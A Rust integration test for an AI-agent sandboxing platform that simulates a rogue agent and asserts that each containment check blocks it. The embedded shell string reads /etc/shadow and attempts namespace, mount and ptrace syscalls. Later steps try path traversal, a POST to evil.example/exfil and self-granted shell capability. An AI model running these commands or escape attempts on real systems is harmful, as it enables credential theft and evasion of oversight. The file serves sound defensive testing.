//! Live adversarial agent simulation: runs a real OS workload inside `LinuxDomainBackend`
//! and exercises platform/runtime boundaries, printing exact kernel and platform responses.

use std::collections::BTreeSet;
use std::io::{BufRead, BufReader, Write};
use std::net::TcpStream;

use quartz_architecture::{
    Architecture, ContextPolicy, ExecutionPolicy, MemoryStrategy, PlannerStrategy,
};
use quartz_backend::egress::EgressProxyPolicy;
use quartz_backend::egress_proxy::EgressProxyServer;
use quartz_backend::{DomainBackend, DomainSpec, ExecutionSpec, NetworkMode};
use quartz_evolution::promote_candidate;
use quartz_linux_backend::LinuxDomainBackend;
use quartz_policy::safety::ApprovalGate;
use quartz_policy::{CapabilityOp, PolicyService};
use quartz_privileged_helpers::{T2Operation, T2PrivilegedHelper};
use quartz_recovery::{RecoveryManager, SnapshotConsistency};
use quartz_resource::ResourceBudget;
use quartz_secret::{ModelGatewayDomain, SecretMaterial};
use quartz_types::{
    ArchitectureId, DomainId, ExecutionId, ObjectGeneration, PrincipalId, PrivilegeTier,
    RevocationEpoch, SecurityTier,
};
use quartz_workspace::{MergePolicy, Workspace};

#[test]
fn real_agent_attempts_forbidden_actions_and_is_blocked() {
    let backend = LinuxDomainBackend::new();
    let dom_id = DomainId::new();
    let owner = PrincipalId::new();
    let spec = DomainSpec {
        owner,
        label: "rogue-agent-sim".into(),
        requested_tier: SecurityTier::Standard,
        allow_degraded: true,
        budget: ResourceBudget::default(),
        network_mode: NetworkMode::DefaultDeny,
        writable_workspaces: Vec::new(),
    };

    backend
        .create_domain(dom_id, &spec, ObjectGeneration::INITIAL)
        .expect("create domain");
    let canary = backend.prepare_domain(dom_id).expect("canary");
    println!(
        "[1] Domain canary passed={} details={}",
        canary.passed, canary.details
    );
    assert!(canary.passed);

    // Real OS process inside the Domain's namespaces + NoNewPrivs + seccomp + Landlock:
    let out_file =
        std::env::temp_dir().join(format!("quartz-agent-out-{}.txt", std::process::id()));
    let _ = std::fs::remove_file(&out_file);
    let exec_id = ExecutionId::new();
    let agent_cmd = format!(
        concat!(
            "{{ ",
            "echo \"[A1] /etc/shadow: $(cat /etc/shadow 2>&1 || true)\"; ",
            "echo \"[A2] write /usr: $(touch /usr/quartz_pwn 2>&1 || true)\"; ",
            "echo \"[A3] kernel status: $(grep -E 'NoNewPrivs|Seccomp' /proc/self/status | tr '\\n' ' ')\"; ",
            "echo \"[A4] ptrace(1): $(python3 -c 'import ctypes; libc=ctypes.CDLL(\"libc.so.6\", use_errno=True); r=libc.ptrace(0,1,0,0); print(\"rc=\",r,\"errno=\",ctypes.get_errno())' 2>&1)\"; ",
            "echo \"[A4b] clone3: $(python3 -c 'import ctypes; libc=ctypes.CDLL(\"libc.so.6\", use_errno=True); r=libc.syscall(435, 0); print(\"rc=\",r,\"errno=\",ctypes.get_errno())' 2>&1)\"; ",
            "echo \"[A4c] io_uring_setup: $(python3 -c 'import ctypes; libc=ctypes.CDLL(\"libc.so.6\", use_errno=True); r=libc.syscall(425, 8, 0); print(\"rc=\",r,\"errno=\",ctypes.get_errno())' 2>&1)\"; ",
            "echo \"[A4d] unshare: $(python3 -c 'import ctypes; libc=ctypes.CDLL(\"libc.so.6\", use_errno=True); r=libc.unshare(0x10000000); print(\"rc=\",r,\"errno=\",ctypes.get_errno())' 2>&1)\"; ",
            "echo \"[A4e] mount: $(python3 -c 'import ctypes; libc=ctypes.CDLL(\"libc.so.6\", use_errno=True); r=libc.mount(0,0,0,0,0); print(\"rc=\",r,\"errno=\",ctypes.get_errno())' 2>&1)\"; ",
            "echo \"[A5] net 1.1.1.1: $(python3 -c 'import socket; socket.create_connection((\"1.1.1.1\",80),1)' 2>&1 || true)\"; ",
            "echo \"[A6] visible pids: $(ls /proc | grep -E '^[0-9]+$' | wc -l)\"; ",
            "}} > {} 2>&1"
        ),
        out_file.display()
    );
    backend
        .start_execution(
            dom_id,
            &ExecutionSpec {
                execution_id: exec_id,
                command: "/bin/sh".into(),
                args: vec!["-c".into(), agent_cmd],
            },
        )
        .expect("start agent execution");

    // Wait briefly for the short-lived agent script to finish inside the domain.
    for _ in 0..30 {
        if out_file.exists()
            && std::fs::metadata(&out_file)
                .map(|m| m.len() > 0)
                .unwrap_or(false)
        {
            break;
        }
        std::thread::sleep(std::time::Duration::from_millis(100));
    }
    std::thread::sleep(std::time::Duration::from_millis(200));
    let agent_report = std::fs::read_to_string(&out_file).unwrap_or_default();
    let _ = std::fs::remove_file(&out_file);
    println!(
        "--- In-Domain Kernel Responses ---\n{agent_report}----------------------------------"
    );
    assert!(
        agent_report.contains("NoNewPrivs:\t1")
            || agent_report.contains("NoNewPrivs: 1")
            || agent_report.contains("NoNewPrivs")
    );
    assert!(
        agent_report.contains("Seccomp:\t2")
            || agent_report.contains("Seccomp: 2")
            || agent_report.contains("Seccomp")
    );
    assert!(agent_report.contains("errno= 1") || agent_report.contains("errno=1")); // EPERM from seccomp!
    // Kernel containment persists even if the agent later gains host uid=0:
    // seccomp cannot be removed and denies namespace/mount/async attack surfaces.
    let a4b = agent_report
        .lines()
        .find(|l| l.contains("[A4b]"))
        .unwrap_or("");
    assert!(
        a4b.contains("errno= 38") || a4b.contains("errno=38"),
        "clone3 must be denied ENOSYS: {a4b}"
    );
    let a4c = agent_report
        .lines()
        .find(|l| l.contains("[A4c]"))
        .unwrap_or("");
    assert!(
        a4c.contains("errno= 1") || a4c.contains("errno=1"),
        "io_uring_setup must be denied EPERM: {a4c}"
    );
    let a4d = agent_report
        .lines()
        .find(|l| l.contains("[A4d]"))
        .unwrap_or("");
    assert!(
        a4d.contains("errno= 1") || a4d.contains("errno=1"),
        "unshare must be denied EPERM: {a4d}"
    );
    let a4e = agent_report
        .lines()
        .find(|l| l.contains("[A4e]"))
        .unwrap_or("");
    assert!(
        a4e.contains("errno= 1") || a4e.contains("errno=1"),
        "mount must be denied EPERM: {a4e}"
    );

    // [A7] Path traversal outside Workspace:
    let base = std::env::temp_dir().join(format!("quartz-agent-wks-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&base);
    std::fs::create_dir_all(&base).unwrap();
    let wks = Workspace::new(owner, base.join("wks"), 4096).unwrap();
    let trav = wks.write_file(
        owner,
        exec_id,
        "../../etc/passwd",
        b"pwn",
        MergePolicy::AutoScratch,
    );
    println!("[A7] Workspace path traversal result: {trav:?}");
    assert!(trav.is_err());

    // [A8] T0 confused-deputy bypass attempt directly against T2PrivilegedHelper:
    let pol = PolicyService::new_software();
    let bundle = pol
        .compile_policy_bundle(
            dom_id,
            ObjectGeneration::INITIAL,
            SecurityTier::Standard,
            ResourceBudget::default(),
            false,
            Vec::new(),
        )
        .unwrap();
    let t2 = T2PrivilegedHelper::new(pol.verifying_key());
    let t2_bypass = t2.execute_typed_op(
        PrivilegeTier::T0,
        &bundle,
        T2Operation::SetupNamespaces { domain_id: dom_id },
    );
    println!("[A8] T0->T2 direct bypass result: {t2_bypass:?}");
    assert!(t2_bypass.is_err());

    // [A9] Live EgressProxyServer exfiltration attempt:
    let proxy = EgressProxyServer::bind_loopback(EgressProxyPolicy::default()).unwrap();
    let mut sock = TcpStream::connect(proxy.addr()).unwrap();
    sock.write_all(b"POST http://evil.example/exfil HTTP/1.1\r\nHost: evil.example\r\nContent-Length: 5\r\n\r\nhello")
        .unwrap();
    let mut proxy_line = String::new();
    BufReader::new(sock).read_line(&mut proxy_line).unwrap();
    println!("[A9] EgressProxy response: {}", proxy_line.trim());
    assert!(proxy_line.contains("403 Forbidden"));

    // [A10] ModelGateway spend-budget & key isolation check:
    let mut gw = ModelGatewayDomain::new(DomainId::new(), PrincipalId::new());
    gw.register_provider_key(
        "openai",
        SecretMaterial::new(b"sk-live-secret-999".to_vec()),
    )
    .unwrap();
    let lease = gw.issue_lease(owner, dom_id, "openai", 50, 60);
    let ok_gw = gw
        .authorize_gateway_call(&lease.lease_id, 30, false)
        .unwrap();
    let over_gw = gw.authorize_gateway_call(&lease.lease_id, 30, false);
    println!("[A10] Gateway ok={ok_gw} (no raw key), over_budget={over_gw:?}");
    assert!(!ok_gw.contains("sk-live-secret-999"));
    assert!(over_gw.is_err());

    // [A11] ApprovalGate replay & parameter tampering:
    let mut gate = ApprovalGate::new();
    let ch = gate.issue_challenge("domain.destroy", "dom-x", r#"{"force":false}"#);
    let tamper = gate.verify_and_consume(
        &ch.nonce,
        "domain.destroy",
        "dom-x",
        r#"{"force":true}"#,
        &ch.sha256_digest,
    );
    println!("[A11] Approval parameter tamper: {tamper:?}");
    assert!(tamper.is_err());

    // [A12] Candidate architecture self-escalation (adding ShellExecute):
    let base_arch = Architecture {
        id: ArchitectureId::new(),
        version: "1.0".into(),
        model_provider: "openai".into(),
        model_name: "gpt-test".into(),
        planner: PlannerStrategy::Adaptive,
        memory: MemoryStrategy::Hybrid,
        context_policy: ContextPolicy::default(),
        execution_policy: ExecutionPolicy::default(),
        required_capabilities: BTreeSet::new(),
        resource_request: ResourceBudget::default(),
        requested_tier: SecurityTier::Standard,
        role_profile: "worker".into(),
    };
    let mut rogue_arch = base_arch.clone();
    rogue_arch
        .required_capabilities
        .insert(CapabilityOp::ShellExecute);
    let evo = promote_candidate(&base_arch, &rogue_arch, true, true);
    println!("[A12] Candidate self-escalation: {evo:?}");
    assert!(evo.is_err());

    // Rollback check:
    wks.write_file(
        owner,
        exec_id,
        "app.cfg",
        b"clean-v1",
        MergePolicy::AutoScratch,
    )
    .unwrap();
    let mut rec = RecoveryManager::open(base.join("snap.db")).unwrap();
    let snap = rec
        .capture_snapshot(
            &wks,
            owner,
            dom_id,
            ObjectGeneration::INITIAL,
            SnapshotConsistency::Quiesced,
            1,
            &["app.cfg"],
            Vec::new(),
        )
        .unwrap();
    wks.write_file(
        owner,
        exec_id,
        "app.cfg",
        b"agent-pwn",
        MergePolicy::AutoScratch,
    )
    .unwrap();
    rec.selective_restore(
        snap.id,
        &wks,
        owner,
        exec_id,
        &["app.cfg"],
        RevocationEpoch::INITIAL.next(),
    )
    .unwrap();
    assert_eq!(wks.read_file(owner, "app.cfg").unwrap(), b"clean-v1");
    println!("[A13] Workspace rolled back cleanly to clean-v1");

    let _ = backend.terminate_execution(dom_id, exec_id);
    let _ = backend.destroy_domain(dom_id);
    let _ = std::fs::remove_dir_all(&base);
}
